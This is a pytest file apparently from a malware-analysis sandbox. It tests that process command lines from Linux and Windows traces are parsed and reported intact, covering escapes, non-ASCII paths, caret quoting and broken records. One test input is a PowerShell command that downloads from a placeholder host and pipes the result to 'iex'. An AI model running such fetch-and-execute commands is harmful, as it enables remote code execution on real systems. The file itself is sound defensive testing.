"""A command line is data. No argument of an exec stops the analysis, or is reported as another one.

Linux procmon joins argv with single spaces and prints it with fmt::Estr, one JSON escape (procmon/linux.cpp
parse_top_stack, print_info), which json.loads has undone. Windows procmon puts it through g_strescape before that."""
from __future__ import annotations

import json

import pytest

from sandboxd.guests import TargetOs
from sandboxd.postprocessing.plugins.plugin_base import CapeConfigSection, PostprocessingConfig
from sandboxd.postprocessing.postprocess import postprocess_analysis_dir
from sandboxd.tests.test_cape_signatures_linux import Trace
from sandboxd.tests import windows_trace as wintrace
from sandboxd.tests.windows_trace import DESKTOP, SERVICES_PID, TEMP

CONFIG = PostprocessingConfig(cape=CapeConfigSection(capa=False, signatures=False, compress_trace=False))


def analysed(trace, tmp_path, os_=TargetOs.UBUNTU):
    """The report of the postprocessing child, or a failure naming the plugin that raised."""
    (tmp_path / "trace.log").write_text(
        "".join(json.dumps(r, ensure_ascii=False) + "\n" for r in trace.records), encoding="utf-8")
    assert postprocess_analysis_dir(tmp_path, CONFIG, os_) == {}
    return json.loads((tmp_path / "cape_results.json").read_text())


def command_of(results, pid):
    """The words of the process's command line, as the report's process has it."""
    import shlex
    [process] = [p for p in results["behavior"]["processes"] if p["process_id"] == pid]
    return shlex.split(process["environ"]["CommandLine"])


def ran(argv):
    trace = Trace(image="/home/user/Desktop/s")
    trace.clone(trace.pid, 101)
    trace.exec(101, " ".join(argv), argv[0])
    trace.clone(trace.pid, 102)                 # something after it, which must still be analysed
    trace.exec(102, "/usr/bin/touch /tmp/x", "/usr/bin/touch")
    return trace


# --- controls: pass on HEAD -------------------------------------------------------------------------------------------

@pytest.mark.parametrize("argv", [["/bin/echo", "hello"], ["/bin/echo", "a", "it's", '"q"', "$x"]])
def test_control_an_ordinary_argument(tmp_path, argv):
    results = analysed(ran(argv), tmp_path)
    assert command_of(results, 101) == argv
    assert command_of(results, 102) == ["/usr/bin/touch", "/tmp/x"]


def test_control_a_windows_path_on_windows(tmp_path):
    trace = wintrace.Trace().launched(DESKTOP + "\\sample.exe", "C:\\Users\\x")
    results = trace.run(tmp_path, "sample.exe")
    [process] = [p for p in results["behavior"]["processes"] if p["process_id"] == wintrace.SAMPLE]
    assert process["environ"]["CommandLine"] == f"{DESKTOP}\\sample.exe C:\\Users\\x"


# --- each of these raised UnicodeDecodeError out of tree_from_log ------------------------------------------

@pytest.mark.parametrize("argv", [
    ["/bin/echo", "\\N"],
    ["/usr/bin/wine", "C:\\Users\\a.exe"],
    ["/usr/bin/wine", "C:\\Users\\a.exe", "-q"],
    ["/bin/sh", "-c", "PS1='\\u@\\h'"],
    ["/bin/echo", "trailing\\"],
    ["/bin/echo", "\\x4"],
])
def test_a_malformed_escape_does_not_stop_the_analysis(tmp_path, argv):
    results = analysed(ran(argv), tmp_path)
    assert command_of(results, 101) == " ".join(argv).split(" ")
    assert command_of(results, 102) == ["/usr/bin/touch", "/tmp/x"]


@pytest.mark.parametrize("os_", [TargetOs.UBUNTU, TargetOs.ANDROID])
def test_both_linux_guests(tmp_path, os_):
    assert command_of(analysed(ran(["/bin/echo", "\\N"]), tmp_path, os_), 101) == ["/bin/echo", "\\N"]


@pytest.mark.parametrize("word", ["\\x41", "a\\nb", "a\\tb", "\\101", "a\\d+"])
def test_a_valid_escape_is_reported_as_it_was_given(tmp_path, word):
    assert command_of(analysed(ran(["/usr/bin/printf", word]), tmp_path), 101) == ["/usr/bin/printf", word]


# --- more of the same ---------------------------------------------------------------------------------------------------------

def test_a_name_that_is_not_ascii(tmp_path):
    """The same second decode turned every UTF-8 character of a command line into two others."""
    argv = ["/bin/cat", "/home/user/Téléchargements/Ünï.txt"]
    assert command_of(analysed(ran(argv), tmp_path), 101) == argv


@pytest.mark.parametrize("script", ["/opt/e.sh", "/opt/é.sh"])      # the first is the control
def test_cron_starting_a_script_the_sample_wrote_under_such_a_name(tmp_path, script):
    """... and so a script the guest starts for the sample was not found to be the sample's."""
    trace = Trace(image="/home/user/Desktop/s")
    trace.records.insert(2, {"Plugin": "procmon", "PID": 900, "PPID": 1, "RunningProcess": "/usr/sbin/cron"})
    trace.names[900] = "/usr/sbin/cron"
    trace.open(script, flags="0x241", ret="0x4")
    trace.clone(900, 901)
    trace.exec(901, f"/bin/sh {script}", "/bin/sh")
    trace.open("/etc/x", flags="0x241", ret="0x4", on=901)
    results = analysed(trace, tmp_path)
    assert [f["target_pid"] for f in results["trace_split"]["followed"]] == [901]


def test_an_exec_whose_file_name_drakvuf_could_not_read(tmp_path):
    """linux.cpp adds FileName only when it read one: KeyError, and no report."""
    trace = ran(["/bin/echo", "x"])
    record = next(r for r in trace.records if r.get("CommandLine") == "/bin/echo x")
    del record["FileName"]
    results = analysed(trace, tmp_path)
    assert command_of(results, 102) == ["/usr/bin/touch", "/tmp/x"]


@pytest.mark.parametrize("command", [
    'C:\\Windows\\System32\\cmd.exe /c echo %TEMP%>nul&del x', f'{DESKTOP}\\s.exe "50% & x!.txt" a^b (c)',
    'powershell.exe -c "iwr http://x.example/a%20b?c=1&d=2 | iex"'])
def test_a_windows_command_line_has_no_caret_that_was_not_there(tmp_path, command):
    """The words were put together as text for cmd.exe: `echo ^%TEMP^%^>nul^&del`, and a signature read that."""
    trace = wintrace.Trace()
    trace.launched(DESKTOP + "\\s.exe", "/S")
    trace.create(wintrace.SAMPLE, 7600, command.split(" ")[0], command)
    trace.sets(7600, "ByTheChild")
    results = analysed(trace, tmp_path, TargetOs.WINDOWS)
    process, = (p for p in results["behavior"]["processes"] if p["process_id"] == 7600)
    assert process["environ"]["CommandLine"] == command


def test_a_windows_command_line_that_is_not_ascii(tmp_path):
    """g_strescape writes the octal of the UTF-8 bytes; behaviour.py joins them again (unescape_glib), the tree did not."""
    path = "C:\\Users\\user\\Téléchargements\\é.exe"
    trace = wintrace.Trace().launched(DESKTOP + "\\sample.exe", path)
    results = trace.run(tmp_path, "sample.exe")
    [process] = [p for p in results["behavior"]["processes"] if p["process_id"] == wintrace.SAMPLE]
    assert process["environ"]["CommandLine"] == f"{DESKTOP}\\sample.exe {path}"


@pytest.mark.parametrize("name", ["e.exe", "é.exe"])                # the first is the control
def test_a_service_registered_under_such_a_name_is_followed(tmp_path, name):
    path = f"{TEMP}\\{name}"
    trace = wintrace.Trace().launched(DESKTOP + "\\sample.exe", "x")
    trace.add("apimon", wintrace.SAMPLE, "CreateServiceW", Event="api_called", CalledFrom="0x1", ReturnValue="0x5d0",
              Arguments=['hSCManager=0x1', 'lpBinaryPathName=0x1000:"' + path.replace("\\", "\\\\") + '"'])
    trace.create(SERVICES_PID, 7600, path, path)
    trace.loads(7600)
    trace.sets(7600, "ByTheService")
    results = trace.run(tmp_path, "sample.exe")
    assert "ByTheService" in wintrace.written(results)


# --- a record nothing here can apply is left out, alone, and the report says so ----------------------------------------

@pytest.mark.parametrize("broken", [
    {"Method": "do_exit", "EventUID": None, "ExitStatus": 0, "ExitStatusStr": "EXIT_SUCCESS"},
    {"Method": "kernel_clone", "Flags": "(null)"},
    {"Method": "do_execveat_common", "CommandLine": "x"},
])
def test_a_record_that_cannot_be_read_costs_itself_only(tmp_path, broken):
    trace = ran(["/bin/echo", "x"])
    record = {**trace.records[-1], "PID": 101, "TID": 101}
    for key in ("CommandLine", "ImagePathName", "FileName", "NewPid"):
        record.pop(key, None)
    trace.records.insert(-2, {**record, **broken})
    results = analysed(trace, tmp_path)
    assert command_of(results, 101) == ["/bin/echo", "x"] and command_of(results, 102) == ["/usr/bin/touch", "/tmp/x"]
    assert [(e["what"], e["count"]) for e in results["incomplete"]] == [("the process tree", 1)]


def test_a_whole_trace_says_nothing_of_it(tmp_path):
    assert "incomplete" not in analysed(ran(["/bin/echo", "\\N"]), tmp_path)


def test_memory_running_out_is_not_one_record(monkeypatch):
    """The postprocessing child's limit is answered per plugin (postprocess.py)."""
    from sandboxd.postprocessing import process_tree

    def full(pstree, entry):
        raise MemoryError

    monkeypatch.setitem(process_tree.METHOD_PARSERS[TargetOs.UBUNTU], "do_exit", full)
    with pytest.raises(MemoryError):
        process_tree.tree_from_log(['{"Method": "do_exit", "PID": 1, "PPID": 0}'], TargetOs.UBUNTU)
